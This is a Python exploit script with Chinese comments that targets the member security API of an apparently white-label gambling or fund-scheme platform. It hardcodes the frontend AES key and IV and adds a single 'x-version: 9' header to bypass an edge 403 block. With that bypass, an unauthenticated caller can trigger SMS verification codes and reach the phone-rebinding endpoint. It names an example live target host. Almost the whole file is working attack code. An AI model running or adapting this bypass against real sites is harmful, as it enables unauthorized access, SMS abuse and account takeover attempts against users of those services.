#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 系白标资金盘 /hall/api/member/user/security/{createSms,modifyPhone}
x-version: 9 单头旁路边缘 403 -> 未登录触发短信发码 / 进入改绑手机业务层

用法:
  python3 hall_security_xversion_bypass.py https://<TARGET_HOST> <siteCode> [+86-13800138000]
  例: python3 hall_security_xversion_bypass.py https://ada333.da333.vip 3316 +86-13800138000

注意: 本机有系统代理时必须让代理不生效(脚本已 trust_env=False),
      否则会拿到代理页造成假 200。
"""

import base64
import hashlib
import json
import sys
import time

import requests
from Crypto.Cipher import AES

requests.packages.urllib3.disable_warnings()

HOST = (sys.argv[1] if len(sys.argv) > 1 else "https://<TARGET_HOST>").rstrip("/")
SITE = sys.argv[2] if len(sys.argv) > 2 else "3316"
PHONE = sys.argv[3] if len(sys.argv) > 3 else "+86-13800138000"
CURRENCY = "USDT"

PATH_GETSYS = "/hall/api/gohal/getSysInfo"
PATH_CREATE = "/hall/api/member/user/security/createSms"
PATH_MODIFY = "/hall/api/member/user/security/modifyPhone"

IV = b"5421698523412578"          # 同系前端固定 IV
STATIC_KEY = b"46233ef7d5e864a0"  # 无 token 实例的固定 ASCII key (16B)

S = requests.Session()
S.trust_env = False               # 不走系统代理


def get_static_token():
    r = S.get(HOST + PATH_GETSYS,
              params={"os_type": 4, "now": int(time.time())},
              headers={"siteCode": SITE, "currency": CURRENCY},
              verify=False, timeout=15)
    r.raise_for_status()
    return r.json().get("data", {}).get("token", "")


def derived_key(token):
    """部分入口用派生 k1 = md5(token + md5hex(token))[2:18]"""
    return hashlib.md5(
        (token + hashlib.md5(token.encode()).hexdigest()).encode()
    ).hexdigest()[2:18].encode()


def enc(obj, key=STATIC_KEY):
    """AES-128-CBC + ZeroPadding(补 0x00, 不是 PKCS7) + base64"""
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * (16 - len(raw) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()


def dec(body, key):
    """响应也可能是明文 JSON, 解不开就原样返回"""
    try:
        raw = base64.b64decode(body)
        out = AES.new(key, AES.MODE_CBC, IV).decrypt(raw).rstrip(b"\x00")
        return out.decode("utf-8", "replace")
    except Exception:
        return None


def call(path, obj, token, xver=True, key=STATIC_KEY):
    headers = {
        "siteCode": SITE,
        "currency": CURRENCY,
        "token": token,
        "x-data-mode": "chipher",     # 产品里就是这个拼写
        "Content-Type": "text/plain",
    }
    if xver:
        headers["x-version"] = "9"    # 关键: 单头旁路边缘封禁
    r = S.post(HOST + path, data=enc(obj, key), headers=headers,
               verify=False, timeout=15)
    return r.status_code, r.text.strip()


def show(tag, path, sc, txt, key):
    plain = dec(txt, key)
    print(f"[{tag}] {path}")
    print(f"    HTTP {sc} len={len(txt)}")
    print(f"    raw  : {txt[:160]}")
    if plain is not None:
        print(f"    plain: {plain[:400]}")
    return plain


def main():
    token = get_static_token()
    print("[*] staticToken =", token or "<EMPTY: siteCode/currency 配错?>")
    if not token:
        return
    k = STATIC_KEY  # 若解不开, 换成 derived_key(token) 再跑

    # ---------- 1. 阴性对照: 不带 x-version 应 403 / 13B ----------
    sc, txt = call(PATH_CREATE, {"phone_number": PHONE, "create_mode": 5},
                   token, xver=False, key=k)
    show("baseline no x-version", PATH_CREATE, sc, txt, k)
    if sc == 403 and len(txt) <= 32:
        print("    -> 边缘封禁确认(不是路径不存在)")

    # ---------- 2. 关键验证: 只加 x-version ----------
    sc, txt = call(PATH_CREATE, {"phone_number": PHONE, "create_mode": 5},
                   token, xver=True, key=k)
    plain = show("with x-version:9", PATH_CREATE, sc, txt, k)
    if sc == 200 and plain and '"code":1' in plain.replace(" ", ""):
        print("    -> 旁路成立: 未登录 call 到发码业务层并拿到'发送成功'回执")

    # ---------- 3. 同级端点复现: modifyPhone ----------
    mod_body = {
        "phone": PHONE,
        "phoneCode": "123456",
        "secondVerify": {"type": 2, "email": "a@b.com", "email_code": "123456"},
    }
    sc0, txt0 = call(PATH_MODIFY, mod_body, token, xver=False, key=k)
    show("baseline no x-version", PATH_MODIFY, sc0, txt0, k)
    sc1, txt1 = call(PATH_MODIFY, mod_body, token, xver=True, key=k)
    show("with x-version:9", PATH_MODIFY, sc1, txt1, k)
    if sc0 == 403 and sc1 == 200:
        print("    -> 同头解封成立; 下游 41032006/账号异常 = 进了业务层但被账号态拦住, 非改绑成功")

    # ---------- 4. 附: create_mode 矩阵(会产生真实发码, 谨慎) ----------
    # for m in (1, 2, 3, 4, 5, 6):
    #     sc, txt = call(PATH_CREATE, {"phone_number": PHONE, "create_mode": m},
    #                    token, xver=True, key=k)
    #     time.sleep(3)
    #     预期: 1/2/3/4/6 -> 1044「短信发送未开启」; 5 -> code=1「发送成功」


if __name__ == "__main__":
    main()